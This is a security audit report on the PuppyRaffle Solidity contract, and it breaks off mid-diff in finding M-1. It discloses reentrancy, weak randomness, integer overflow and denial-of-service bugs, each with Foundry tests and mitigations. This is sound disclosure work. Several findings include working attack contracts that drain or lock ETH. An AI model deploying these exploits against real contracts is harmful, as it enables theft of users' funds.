<!-- ---
title: Puppy Raffle Audit Report
author: Lruquaf
date: September 12, 2025
header-includes:
  - \usepackage{titling}
  - \usepackage{graphicx}
---

\begin{titlepage}
    \centering
    \begin{figure}[h]
        \centering
        \includegraphics[width=0.5\textwidth]{logo.pdf} 
    \end{figure}
    \vspace*{2cm}
    {\Huge\bfseries Puppy Raffle Audit Report\par}
    \vspace{1cm}
    {\Large Version 1.0\par}
    \vspace{2cm}
    {\Large\itshape Lruquaf\par}
    \vfill
    {\large \today\par}
\end{titlepage}

\maketitle -->


<div align="center">

<img src="logo.png" alt="Logo" width="220">

# Puppy Raffle Audit Report

**Version 1.0**  
*Lruquaf*  
September 11, 2025

---

</div>

<!-- Your report starts here! -->

Prepared by: [Lruquaf](https://linktr.ee/yavuzselimtuncer02)<br>


# Table of Contents
- [Puppy Raffle Audit Report](#puppy-raffle-audit-report)
- [Table of Contents](#table-of-contents)
- [Protocol Summary](#protocol-summary)
- [Disclaimer](#disclaimer)
- [Risk Classification](#risk-classification)
- [Audit Details](#audit-details)
  - [Scope](#scope)
  - [Roles](#roles)
- [Executive Summary](#executive-summary)
  - [Protocol at a Glance](#protocol-at-a-glance)
  - [Audit Methodology (Foundry • Slither • Aderyn • Manual)](#audit-methodology-foundry--slither--aderyn--manual)
    - [Foundry test design:](#foundry-test-design)
  - [Issues found](#issues-found)
- [Findings](#findings)
  - [High](#high)
    - [\[H-1\] Reentrancy attack in `PuppyRaffle::refund` allows entrant to drain raffle balance](#h-1-reentrancy-attack-in-puppyrafflerefund-allows-entrant-to-drain-raffle-balance)
    - [\[H-2\] Weak randomness in `PuppyRaffle::selectWinner` allows users to influence or predict the winner and winning puppy](#h-2-weak-randomness-in-puppyraffleselectwinner-allows-users-to-influence-or-predict-the-winner-and-winning-puppy)
    - [\[H-3\] Integer overflow risk in `PuppyRaffle::totalFees` can cause losing fees](#h-3-integer-overflow-risk-in-puppyraffletotalfees-can-cause-losing-fees)
    - [\[H-4\] Using a restricted contract-balance check to authorize fee withdrawals can permanently lock ETH in the protocol](#h-4-using-a-restricted-contract-balance-check-to-authorize-fee-withdrawals-can-permanently-lock-eth-in-the-protocol)
    - [\[H-5\] The method for removing a refunded address from the array leads to incorrect fee and prize pool calculations and may result in a zero-address winner](#h-5-the-method-for-removing-a-refunded-address-from-the-array-leads-to-incorrect-fee-and-prize-pool-calculations-and-may-result-in-a-zero-address-winner)
  - [Medium](#medium)
    - [\[M-1\] Looping through players array is a potential DoS attack, incrementing gas costs for future entrants](#m-1-looping-through-players-array-is-a-potential-dos-attack-incrementing-gas-costs-for-future-entrants)
    - [\[M-2\] Unsafe casting risk in `PuppyRaffle::totalFees` can cause losing fees](#m-2-unsafe-casting-risk-in-puppyraffletotalfees-can-cause-losing-fees)
    - [\[M-3\] Smart contract wallet or malicious winners without `fallback` and `receive` functions block the start of a new raffle](#m-3-smart-contract-wallet-or-malicious-winners-without-fallback-and-receive-functions-block-the-start-of-a-new-raffle)
  - [Low](#low)
    - [\[L-1\] `PuppyRaffle::getActivePlayerIndex` function returns 0 for nonexistent players and the player at 0 index, causing confusion to 0th entrant](#l-1-puppyrafflegetactiveplayerindex-function-returns-0-for-nonexistent-players-and-the-player-at-0-index-causing-confusion-to-0th-entrant)
    - [\[L-2\] NFT rarity probabilities are miscomputed, potentially misleading users](#l-2-nft-rarity-probabilities-are-miscomputed-potentially-misleading-users)
    - [\[L-3\] Time-boundary check in selectWinner overlaps with final entry moment](#l-3-time-boundary-check-in-selectwinner-overlaps-with-final-entry-moment)
    - [\[L-4\] Fee multiplication can overflow, enabling underpayment or free entries](#l-4-fee-multiplication-can-overflow-enabling-underpayment-or-free-entries)
    - [\[L-5\] `PuppyRaffle::entranceFee` lacks a minimum bound; integer division can zero out prize pool/fees](#l-5-puppyraffleentrancefee-lacks-a-minimum-bound-integer-division-can-zero-out-prize-poolfees)
  - [Informational](#informational)
    - [\[I-1\] Solidity pragma should be specific and current version, not wide and old version](#i-1-solidity-pragma-should-be-specific-and-current-version-not-wide-and-old-version)
    - [\[I-2\] Missing checks for `address(0)` when assigning values to address state variables](#i-2-missing-checks-for-address0-when-assigning-values-to-address-state-variables)
    - [\[I-3\] `PuppyRaffle::selectWinner` does not follow CEI, which is best practice](#i-3-puppyraffleselectwinner-does-not-follow-cei-which-is-best-practice)
    - [\[I-4\] `PuppyRaffle::selectWinner` should use `_mint` instead of `_safeMint` for avoiding potential reentrancy risks](#i-4-puppyraffleselectwinner-should-use-_mint-instead-of-_safemint-for-avoiding-potential-reentrancy-risks)
    - [\[I-5\] Using magic numbers are not recommended for code readiness](#i-5-using-magic-numbers-are-not-recommended-for-code-readiness)
    - [\[I-6\] Events should be emitted for state changes](#i-6-events-should-be-emitted-for-state-changes)
    - [\[I-7\] Unused code block should be removed](#i-7-unused-code-block-should-be-removed)
    - [\[I-8\] A consistent naming standard for storage and immutable variables should be followed](#i-8-a-consistent-naming-standard-for-storage-and-immutable-variables-should-be-followed)
    - [\[I-9\] A struct-based, single-source rarity configuration over parallel mappings should be preferred](#i-9-a-struct-based-single-source-rarity-configuration-over-parallel-mappings-should-be-preferred)
    - [\[I-10\] Missing check for empty players array](#i-10-missing-check-for-empty-players-array)
    - [\[I-11\] Index frequently queried event fields for more effective log filtering](#i-11-index-frequently-queried-event-fields-for-more-effective-log-filtering)
    - [\[I-12\] Add liveness for winner selection via Chainlink Automation](#i-12-add-liveness-for-winner-selection-via-chainlink-automation)
    - [\[I-13\] Insufficient test coverage; raise to =\> 90% for reliability and maintainability](#i-13-insufficient-test-coverage-raise-to--90-for-reliability-and-maintainability)
  - [Gas](#gas)
    - [\[G-1\] Unchanged variables should be marked as `immutable` or `constant`](#g-1-unchanged-variables-should-be-marked-as-immutable-or-constant)
    - [\[G-2\] Storage variables in a loop should be cached](#g-2-storage-variables-in-a-loop-should-be-cached)
    - [\[G-3\] Prefer external over public for externally called-only functions](#g-3-prefer-external-over-public-for-externally-called-only-functions)
    - [\[G-4\] Redundant assignment to default value wastes gas](#g-4-redundant-assignment-to-default-value-wastes-gas)

# Protocol Summary

This project is to enter a raffle to win a cute dog NFT. The protocol should do the following:

1. Call the `enterRaffle` function with the following parameters:
   1. `address[] participants`: A list of addresses that enter. You can use this to enter yourself multiple times, or yourself and a group of your friends.
2. Duplicate addresses are not allowed
3. Users are allowed to get a refund of their ticket & `value` if they call the `refund` function
4. Every X seconds, the raffle will be able to draw a winner and be minted a random puppy
5. The owner of the protocol will set a feeAddress to take a cut of the `value`, and the rest of the funds will be sent to the winner of the puppy.

# Disclaimer

The Lruquaf makes all effort to find as many vulnerabilities in the code in the given time period, but holds no responsibilities for the findings provided in this document. A security audit by the team is not an endorsement of the underlying business or product. The audit was time-boxed and the review of the code was solely on the security aspects of the Solidity implementation of the contracts.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

We use the [CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity) severity matrix to determine severity. See the documentation for more details.

# Audit Details 

- Commit Hash: 2a47715b30cf11ca82db148704e67652ad679cd8

## Scope 

```
./src/
#-- PuppyRaffle.sol
```

## Roles
Owner - Deployer of the protocol, has the power to change the wallet address to which fees are sent through the `changeFeeAddress` function.
Player - Participant of the raffle, has the power to enter the raffle with the `enterRaffle` function and refund value through `refund` function.

# Executive Summary

We reviewed PuppyRaffle, an ERC-721 raffle minter where users pay an `entranceFee` to enter, may request refunds, and—after a timed interval—a winner is selected to receive both a puppy NFT and a share of the pot while fees accrue to a `feeAddress`. Using a combination of Foundry (unit, fuzz, and invariant tests), Slither and Aderyn (static analysis), and deep manual review, we identified multiple critical issues that affect fund safety, fairness, and liveness. The most severe are: a reentrancy vulnerability in refund, predictable/abusable randomness in selectWinner and rarity assignment, winner selection over inactive (zero) entries leading to DoS, and accounting mismatches that can break fee withdrawal and payouts. We recommend upgrading to Solidity `=>0.8.x`, enforcing CEI + ReentrancyGuard, switching to verifiable randomness (e.g., Chainlink VRF), replacing array-based participant tracking with O(1) membership sets, and correcting accounting & metadata logic before mainnet deployment.

## Protocol at a Glance

Users call `enterRaffle(address[] newPlayers)` paying `entranceFee * newPlayers.length`. Duplicates are intended to be disallowed. `refund(uint256 playerIndex)` returns one ticket’s fee and marks the slot inactive. After `raffleDuration` elapses, `selectWinner()` selects a winner, sends 80% of collected funds as prize, accrues 20% as protocol fees, mints a puppy NFT, and restarts the round. Owner can update `feeAddress`. Rarity tiers (70/25/5) map to image URIs; metadata is base64-encoded on-chain; last winner recorded in `previousWinner`.

## Audit Methodology (Foundry • Slither • Aderyn • Manual)

Matched implementation to the stated goals (no duplicates, refunds, timed draws, fee split).

### Foundry test design:

**Unit & fuzz tests:** entry/refund edge cases; duplicate handling; time-gated winner selection; fee/prize distribution; metadata formatting.

**Invariants:** conservation of ETH (deposits = refunds + prize + fees), no reentrancy-based balance inflation, no zero-address winners, supply increments exactly once per successful draw, duplicate-free active set.

**Static analysis & Manual review:** Slither/Aderyn detectors for reentrancy, dangerous external calls, unbounded loops, timestamp/entropy usage, type truncation/overflow, access control, ERC-721 compliance. Line-by-line reasoning over payout logic, randomness, array management, metadata JSON, and failure modes (DoS, griefing, liveness).

## Issues found

| Severity | Issues Found |
| -------- | ------------ |
| High     | 5            |
| Medium   | 3            |
| Low      | 5            |
| Info     | 13           |
| Gas      | 4            |
| Total    | 30           |


# Findings

## High

### [H-1] Reentrancy attack in `PuppyRaffle::refund` allows entrant to drain raffle balance

**Location:** `PuppyRaffle.sol: 101-104`

**Description:** `PuppyRaffle::refund` function does not follow the Checks-Effects-Interactions (CEI) pattern. Because the external call to `msg.sender` occurs before the `players` array is updated, a malicious participant can reenter the function during execution. This also opens a cross-function reentrancy window by interacting `PuppyRaffle::selectWinner` but in a low likelihood.

**Impact:** An attacker could repeatedly reenter the function and drain the entire contract balance, resulting in a complete loss of funds. Also for a secondary impact, the attacker can call `PuppyRaffle::selectWinner` after the refund and remain eligible for the lucky winner.

**Proof of Concept:**

1. User enters the raffle
2. Attacker sets up a contract with a `fallback` function that calls `PuppyRaffle::refund`
3. Attacker enters the raffle
4. Attacker calls `PuppyRaffle::refund` from their attack contract, draining the PuppyRaffle balance.

<details>
<summary>Proof of Code</summary>

Add the following to `PuppyRaffle.t.sol`:

```javascript
    function testReentrancy() public playersEntered {
        ReentrancyAttacker attackerContract = new ReentrancyAttacker(address(puppyRaffle));
        address attacker = makeAddr("attacker");
        vm.deal(attacker, 1 ether);

        uint256 startingAttackContractBalance = address(attackerContract).balance;
        uint256 startingPuppyRaffleBalance = address(puppyRaffle).balance;

        vm.prank(attacker);
        attackerContract.attack{value: entranceFee}();

        console.log("attackerContract balance: ", startingAttackContractBalance);
        console.log("puppyRaffle balance: ", startingPuppyRaffleBalance);
        console.log("ending attackerContract balance: ", address(attackerContract).balance);
        console.log("ending puppyRaffle balance: ", address(puppyRaffle).balance);
    }
```

And the following code as well:

```javascript
    contract ReentrancyAttacker {
        PuppyRaffle raffle;
        uint256 entranceFee;
        uint256 attackerIndex;

        constructor(address raffleAddress) {
            raffle = PuppyRaffle(raffleAddress);
            entranceFee = raffle.entranceFee();
        }

        function attack() public payable {
            address[] memory players = new address[](1);
            players[0] = address(this);

            raffle.enterRaffle{value: entranceFee}(players);
            attackerIndex = raffle.getActivePlayerIndex(address(this));
            raffle.refund(attackerIndex);
        }

        receive() external payable {
            if (address(raffle).balance >= entranceFee) {
                raffle.refund(attackerIndex);
            }
        }

        fallback() external payable {
            if (address(raffle).balance >= entranceFee) {
                raffle.refund(attackerIndex);
            }
        }
    }
```
</details><br>

**Recommneded Mitigation:**

Follow the CEI pattern by putting `players` array state change and event emission lines before the external call to `msg.sender`.

<details>
<summary>CEI Implemented Code</summary>

```diff
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

+       players[playerIndex] = address(0);
+      emit RaffleRefunded(playerAddress);

        payable(msg.sender).sendValue(entranceFee);

-        players[playerIndex] = address(0);
-        emit RaffleRefunded(playerAddress);
    }
```
</details>

### [H-2] Weak randomness in `PuppyRaffle::selectWinner` allows users to influence or predict the winner and winning puppy

**Location:** `PuppyRaffle.sol: 129, 139`

**Description:** Hashing `msg.sender`, `block,timestamp` and `block.difficulty` together creates a predictable final number. A predictable number is not a good random number. Malicious users can manipulate these values or know them ahead of time to choose the winner of the raffle themselves.
**Note:** This additionally means users could front-run this function and call `refund` if they see they are not the winner.

**Impact:** Any user can influence the winner of the raffle, winning the money and selecting the `rarest` puppy. Making the entire raffle worthless if a gas war to choose a winner results.

**Proof of Concept:**
As shown in the code below, the `PuppyRaffle::selectWinner` function relies on `block.timestamp`, `block.difficulty`, and `msg.sender` to generate randomness. Because the attacker both controls `msg.sender` and can decide exactly when to call selectWinner(), these values are knowable or manipulable at the time of the call. By precomputing which address will map to the winning index under those conditions, the attacker can enter the raffle with that address and then guarantee themselves as the winner.

<details> <summary>Predicted Winner using Pre-calculated msg.sender</summary>

```javascript
    function testWeakRandomness(address attacker) public playersEntered {
        vm.warp(block.timestamp + duration + 100);
        vm.roll(block.number + 10);

        vm.assume(4 == uint256(keccak256(abi.encodePacked(attacker, block.timestamp, block.difficulty))) % 5);

        address[] memory players = new address[](1);
        players[0] = attacker;

        vm.deal(attacker, 1 ether);

        vm.prank(attacker);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        vm.prank(attacker);
        puppyRaffle.selectWinner();

        assert(puppyRaffle.previousWinner() == attacker);
    }
```

</details><br>

Using on-chain values as a randomness seed is a [well-documented attack vector](https://betterprogramming.pub/how-to-generate-truly-random-numbers-in-solidity-and-blockchain-9ced6472dbdf) in the blockchain space.

**Recommended Mitigation:**
1. Consider using a cryptographically provable random number generator such as [Chainlink VRF](https://docs.chain.link/vrf)
2. Use a commit-reveal scheme with a slashing or collateral mechanism.

### [H-3] Integer overflow risk in `PuppyRaffle::totalFees` can cause losing fees

**Location:** `PuppyRaffle.sol: 134`

**Description:** In solidity versions prior to `0.8.0` integers were subject to integer overflows. In foundry chisel we can see that:

```javascript
    uint64 myVar = type(uint64).max
    // 18446744073709551615
    myVar = myVar + 1
    // myVar will be 0
```

**Impact:** In `PuppyRaffle::selectWinner`, `totalFees` are accumulated for the `feeAddress` to collect later in `PuppyRaffle::withdrawFees`. However, if the `totalFees` variable overflows, the `feeAddress` may not collect the correct amount of fees, leaving fees permanently stuck in the contract.

**Proof of Concept:**
Raffles with 4 and 90 players are concluded. Then actual total fees seem less than expected total fees.

<details> <summary>Overflowed Integer</summary>

```javascript
    function testTotalFeesOverflow() public playersEntered {
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        puppyRaffle.selectWinner();

        uint256 startingTotalFees = puppyRaffle.totalFees();
        console.log("Starting Total Fees: ", startingTotalFees);

        uint256 playersNum = 90;
        address[] memory players = new address[](playersNum);
        for (uint256 i = 0; i < playersNum; i++) {
            players[i] = address(i);
        }

        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        puppyRaffle.selectWinner();

        uint256 endingTotalFees = puppyRaffle.totalFees();
        console.log("Ending Total Fees: ", endingTotalFees);

        assert(endingTotalFees < startingTotalFees);
    }
```

</details><br>
If Puppy Raffle receives more than 18 ETH in fees, we're going to see overflow issues!<br><br>

**Recommended Mitigation:** 
1. Consider using a newer solidity version upper than `0.8.0` that does not allow integer overflows by default.
    ```diff
    -   pragma solidity ^0.7.6;
    +   pragma solidity 0.8.30;
    ```
2. Alternatively, you should use Openzeppelin's SafeMath library with an older version than `0.8.0`.
3. Use a `uint256` instead of a `uint64` for `totalFees`.
    ```diff
    -   uint64 public totalFees = 0;
    +   uint256 public totalFees = 0;
    ```

### [H-4] Using a restricted contract-balance check to authorize fee withdrawals can permanently lock ETH in the protocol

**Location:** `PuppyRaffle.sol: 158`

**Description:** The protocol currently allows fee withdrawals only when `address(this).balance == uint256(totalFees)`. This appears to be used as a proxy for “no active raffle / no active players” inferred from the revert message (documentation does not state this explicitly). After a raffle is finalized via `PuppyRaffle::selectWinner`, fees can be withdrawable. However, as soon as a new player joins the next raffle, `address(this).balance` will differ from `PuppyRaffle::totalFees`, and fee withdrawals are blocked again.<br><br>

There are multiple ways for the equality `address(this).balance == uint256(totalFees)` to be broken —temporarily or permanently— after which `PuppyRaffle::withdrawFees` becomes unusable.

**Impact:** Once the equality is broken, the fees accumulated by the protocol cannot be withdrawn to `PuppyRaffle::feeAddress`. Fees can become permanently stuck in the contract, degrading protocol operations and revenue flow.

**Proof of Concept:**
There are multiple, independent ways to desynchronize `address(this).balance` from `uint256(totalFees)`, making `PuppyRaffle::withdrawFees` perpetually revert. Below are three representative vectors.

1. Cross-function reentrancy: A malicious winner contract re-enters `PuppyRaffle::enterRaffle` during `PuppyRaffle::selectWinner` (when ETH is sent to the winner), creating an “active player” within the same transaction and breaking the equality check. Although it is a low probability scenario, it does disrupt the operation of the protocol, even if temporarily.

    <details>
    <summary>Block through reentrancy</summary>

    1. Multiple `FeeBlocker.sol` contracts enter the raffle.
    2. Time advances; `PuppyRaffle::selectWinner` is called.
    3. Prize transfer to the winner triggers `FeeBlocker::receive`, which calls `FeeBlocker::attack` -> `PuppyRaffle::enterRaffle`.
    4. The contract now has an active player and a balance that differs from `PuppyRaffle::totalFees`.
    5. `PuppyRaffle::withdrawFees` reverts with the “active players” check.

    ```javascript
        contract FeeBlocker is IERC721Receiver {
            PuppyRaffle raffle;
            uint256 entranceFee;
            uint256 attackerId;

            constructor(address raffleAddress, uint256 _attackerId) {
                raffle = PuppyRaffle(raffleAddress);
                entranceFee = raffle.entranceFee();
                attackerId = _attackerId;
            }

            function attack() public payable {
                address[] memory players = new address[](1);
                players[0] = address(this);

                raffle.enterRaffle{value: entranceFee}(players);
            }

            function onERC721Received(address, address, uint256, bytes calldata) external pure override returns (bytes4) {
                return IERC721Receiver.onERC721Received.selector;
            }

            receive() external payable {
                attack();
            }
        }
    ```

    ```javascript
        function testBlockWithdrawFees() public {
            uint256 playersNum = 4;
            address[] memory players = new address[](playersNum);

            for (uint256 i; i < playersNum; i++) {
                FeeBlocker entrant = new FeeBlocker(address(puppyRaffle), i);
                players[i] = address(entrant);
            }

            puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            puppyRaffle.selectWinner();

            console.log("Contract Balance: ", address(puppyRaffle).balance);
            console.log("Total Fees: ", uint256(puppyRaffle.totalFees()));

            assert(address(puppyRaffle).balance > uint256(puppyRaffle.totalFees()));
            vm.expectRevert("PuppyRaffle: There are currently players active!");
            puppyRaffle.withdrawFees();
        }
    ```
    </details><br>

2. Integer overflow: As noted in [H-3], `PuppyRaffle::totalFees` uses a narrow integer type and can overflow. Once it wraps/truncates, `PuppyRaffle::totalFees` no longer reflects the actual fee pool, the equality condition breaks, and `PuppyRaffle::withdrawFees` becomes permanently unusable.

    <details>
    <summary>Block through integer overflow</summary>

    Run one raffle, then a second raffle with enough players to push `PuppyRaffle::totalFees` past the type's max. After overflow, `endingTotalFees < startingTotalFees`. Even with no active players, the “balance equals fees” gate can’t be satisfied, so withdrawals revert.

    1. Finalize a raffle and record `startingTotalFees`.
    2. Run a large raffle (e.g., 90 entrants) so `PuppyRaffle::totalFees` exceeds the small type’s limit.
    3. `PuppyRaffle::totalFees` wraps to a smaller value (endingTotalFees < startingTotalFees).
    4. Call `PuppyRaffle::withdrawFees` -> reverts due to the brittle equality check.

    ```javascript
        function testTotalFeesOverflow() public playersEntered {
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            puppyRaffle.selectWinner();

            uint256 startingTotalFees = puppyRaffle.totalFees();
            console.log("Starting Total Fees: ", startingTotalFees);

            uint256 playersNum = 90;
            address[] memory players = new address[](playersNum);
            for (uint256 i = 0; i < playersNum; i++) {
                players[i] = address(i);
            }

            puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            puppyRaffle.selectWinner();

            uint256 endingTotalFees = puppyRaffle.totalFees();
            console.log("Ending Total Fees: ", endingTotalFees);

            assert(endingTotalFees < startingTotalFees);

            // Even though there is no active player, the function call 
            // is rejected because the equality is broken!
            vm.expectRevert("PuppyRaffle: There are currently players active!");
            puppyRaffle.withdrawFees();
        }
    ```
    </details><br>

3. Forced ETH via selfdestruct: An attacker can unilaterally force-send ETH to the raffle using `selfdestruct`, which cannot be blocked. This permanently desynchronizes the raw balance from internal accounting and breaks the equality gate.

    <details>
    <summary>Block through selfdestruct</summary>

    A tiny helper contract’s `SelfDestructor::receive` immediately selfdestructs itself to the raffle address, force-sending ETH. Since `PuppyRaffle::totalFees` is unchanged while `address(this).balance` increases, the equality condition is irreparably broken and fee withdrawals revert.

    1. Finalize a raffle to reach a “withdrawable” moment.
    2. Deploy `SelfDestructor.sol` pointing to the raffle.
    3. Send it a small amount of ETH -> it selfdestructs to the raffle.
    4. Call `PuppyRaffle::withdrawFees` -> reverts due to the fragile equality check.

    ```javascript
        contract SelfDestructor {
            PuppyRaffle raffle;

            constructor(address raffleAddress) {
                raffle = PuppyRaffle(raffleAddress);
            }

            receive() external payable {
                selfdestruct(payable(address(raffle)));
            }
        }
    ```

    ```javascript
        function testBlockFeesWithSelfdestruct() public playersEntered {
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            puppyRaffle.selectWinner();

            SelfDestructor selfDestructor = new SelfDestructor(address(puppyRaffle));
            (bool success,) = address(selfDestructor).call{value: 0.01 ether}("");

            console.log("CALL SUCCESS: ", success);

            vm.expectRevert("PuppyRaffle: There are currently players active!");
            puppyRaffle.withdrawFees();
        }
    ```
    </details><br>

**Recommended Mitigation:** Using `address(this).balance == totalFees` as a proxy for “safe to withdraw” is fragile. Instead, make withdrawability an explicit state of the raffle, and gate functions by that state. Model the raffle lifecycle with simple states. Allow entries only when OPEN, pick a winner when SELECTING_WINNER, and withdraw fees only when CLOSED. This removes any reliance on the raw contract balance.<br>

Minimal state machine:<br>
1. OPEN - Raffle is live; users can enter/leave.
2. SELECTING_WINNER - Entries are blocked; winner is selected and prize is paid.
3. CLOSED - Prize is settled; protocol fees can be withdrawn. Then flip back to OPEN to start the next round.<br>

Optional: Add automation (e.g., Chainlink Automation) to trigger transitions on time or conditions.<br>

This design makes fee withdrawals depend on intentional state transitions and internal accounting, not on the volatile contract balance—eliminating the lockup scenarios caused by reentrancy, overflow/rounding, or forced ETH.

### [H-5] The method for removing a refunded address from the array leads to incorrect fee and prize pool calculations and may result in a zero-address winner

**Location:** `PuppyRaffle.sol: 103`

**Description:** In `PuppyRaffle::refund`, the refunded address is replaced with the zero address at its index rather than being removed from the `PuppyRaffle::players` array. Only that index is reset to the default `address(0)`, so the array length remains unchanged and the index now holds a zero address. As a result, logic in `PuppyRaffle::selectWinner` that depends on the length of `PuppyRaffle::players` performs incorrect calculations.

**Impact:** After any refund, the `PuppyRaffle::players` array length does not change even though the number of active players decreases. Calculations based on `players.length` become skewed, causing values such as `PuppyRaffle::prizePool` and `PuppyRaffle::totalFees` to be derived incorrectly. The protocol may also treat an index containing a zero address as if a player still exists there. The invariant referenced in [H-4] —`address(this).balance == totalFees`— no longer holds, because fee accounting relies on a stale `players.length` and can overcount relative to the actual ETH held by the contract. Another impact is that the raffle can proceed with fewer than the intended minimum of four active participants. For example, if five players enter and two receive refunds, `PuppyRaffle::selectWinner` will still execute because `players.length` remains five, even though only three active players remain.

**Proof of Concept:** The code below demonstrates that, after multiple refunds, finalizing a raffle can compute a prizePool that exceeds the contract’s ETH balance, producing an “insufficient balance” error and preventing the raffle from being finalized.

<details>
<summary>DoS through insufficient balance</summary>

1. Create 10 players and append a distinct “refunded” address (total length 11).
2. Enter the raffle with `entranceFee * players.length`.
3. Advance time and block to make the raffle eligible for selection.
4. Look up the refunded player’s index, fund that address, and call `PuppyRaffle::refund`.
5. Call `PuppyRaffle::selectWinner`.
6.Compare `expectedTotalFees` with `puppyRaffle.totalFees()` and observe the miscalculation.

```javascript
    function testWrongCalculationTotalFees() public {
        uint256 playersNum = 10;
        address refundedAddress = makeAddr("refunded");
        address[] memory players = new address[](playersNum + 1);
        for (uint256 i = 0; i < playersNum; i++) {
            players[i] = address(i + 1);
        }
        players[10] = refundedAddress;
        puppyRaffle.enterRaffle{value: entranceFee * players.length}(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        uint256 indexOfPlayer = puppyRaffle.getActivePlayerIndex(refundedAddress);
        vm.deal(refundedAddress, 1 ether);
        vm.prank(refundedAddress);
        puppyRaffle.refund(indexOfPlayer);

        puppyRaffle.selectWinner();

        uint256 expectedTotalFees = ((playersNum) * entranceFee * 20) / 100;
        uint256 calculatedTotalFees = puppyRaffle.totalFees();
        assert(expectedTotalFees < calculatedTotalFees);
    }
```

</details><br>

The following test shows that the winning index can land on a refunded (zero) address. In that case, the NFT cannot be minted to the zero address and the call reverts, preventing the protocol from operating as intended.

<details>
<summary>DoS through zero address winner</summary>

1. Create an array of 10 player addresses.
2. Enter the raffle with `entranceFee * players.length`.
3. Advance time and block to enable winner selection.
4. Pseudo-randomly choose an index, fund that address, and call `PuppyRaffle::refund`.
5. Expect `PuppyRaffle::selectWinner` to revert with “ERC721: mint to the zero address”.

```javascript
    function testDoSWithRefundedWinner() public {
        uint256 playersNum = 10;
        address[] memory players = new address[](playersNum);
        for (uint256 i = 0; i < playersNum; i++) {
            players[i] = address(i);
        }
        puppyRaffle.enterRaffle{value: entranceFee * players.length}(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        uint256 refundedIndex =
            uint256(keccak256(abi.encodePacked(address(this), block.timestamp, block.difficulty))) % players.length;
        vm.deal(address(refundedIndex), 1 ether);
        vm.prank(address(refundedIndex));
        puppyRaffle.refund(refundedIndex);
        vm.expectRevert("ERC721: mint to the zero address");
        puppyRaffle.selectWinner();
    }
```

</details><br>

**Recommended Mitigation:** The simplest and most reliable fix is to overwrite the refunded index with the last element of array and then `pop()` the last element. This keeps the array length equal to the number of active participants and prevents zero-address holes that can lead to DoS conditions.

```diff
-   players[playerIndex] = address(0);
+   players[playerIndex] = players[players.length - 1];
+   // Remove the last element
+   players.pop();
```

## Medium

### [M-1] Looping through players array is a potential DoS attack, incrementing gas costs for future entrants

**Location:** `PuppyRaffle.sol: 86-90`

**Description:** Looping through players array to check for duplicates in `PuppyRaffle::enterRaffle` function can cause a potential denial of service (DoS) attack. As the `PuppyRaffle::players` array is growing, there will more iteration for checking duplicates on the array. Thus, every new player is an additional check the loop will have to make.

**Impact:** The first entrants have a great gas cost advantage against later entrants, discouraging later users from entering and causing a rush at the start of a raffle to be one of the first entrants in queue. Even someone who will enter the raffle much later, can not be able to enter the raffle due to extensive gas cost and can exceed block gas limit. An attacker might make the `PuppyRaffle::players` array so big that no one else enters, guaranteeing themselves the win.

**Proof of Concept:** If we have a 1000 and a 100 players arrays, the gas cost will be as such:<br><br>
Gas cost of the first 1000 players:  417422202<br>
Gas cost of the next 100 players:  479538756<br><br>
The whole gas cost of next 100 players is more than even previous 1000 players.

<details>
<summary>Proof of Code</summary>

```javascript
    function testDenialOfService() public {
        // Foundry lets us set a gas price
        vm.txGasPrice(1);

        // Creates 1000 addresses
        uint256 playersNum = 1000;
        address[] memory players = new address[](playersNum);
        for (uint256 i = 0; i < players.length; i++) {
            players[i] = address(i);
        }

        // Gas calculations for first 1000 players
        uint256 gasStart = gasleft();
        puppyRaffle.enterRaffle{value: entranceFee * players.length}(players);
        uint256 gasEnd = gasleft();
        uint256 gasUsedFirst = (gasStart - gasEnd) * tx.gasprice;
        console.log("Gas cost of the first 1000 players: ", gasUsedFirst);

        // Creates another array of 100 players
        uint256 playersNumSec = 100;
        address[] memory playersTwo = new address[](playersNumSec);
        for (uint256 i = 0; i < playersTwo.length; i++) {
            playersTwo[i] = address(i + playersNum);
        }

        // Gas calculations for second 100 players
        uint256 gasStartTwo = gasleft();
        puppyRaffle.enterRaffle{value: entranceFee * playersTwo.length}(playersTwo);
        uint256 gasEndTwo = gasleft();
        uint256 gasUsedSecond = (gasStartTwo - gasEndTwo) * tx.gasprice;
        console.log("Gas cost of the second 100 players: ", gasUsedSecond);

        assert(gasUsedFirst < gasUsedSecond);
    }
```

</details><br>

**Recommended Mitigation:**
1. Consider allowing duplicates. Users can make new addresses anyway, so a check for duplicate does not prevent the same person from entering multiple times, only the same wallet address.
2. Consider a mapping to check duplicates. This would allow you to check duplicates in constant time, instead of linear time. You could have each raffle have a uint256 id, and the mapping would be a player address mapped to the raffle Id.

<details>
<summary>Raffle Id Mapping Solution</summary>

```diff
+    mapping(address => uint256) public addressToRaffleId;
+    uint256 public raffleId = 0;
    .
    .
    .
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
+       // Check for duplicates only from the new players
+       for (uint256 i = 0; i < newPlayers.length; i++) {
+          require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
+       }
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
+            addressToRaffleId[newPlayers[i]] = raffleId;
        }

-        // Check for duplicates
-        for (uint256 i = 0; i < players.length; i++) {
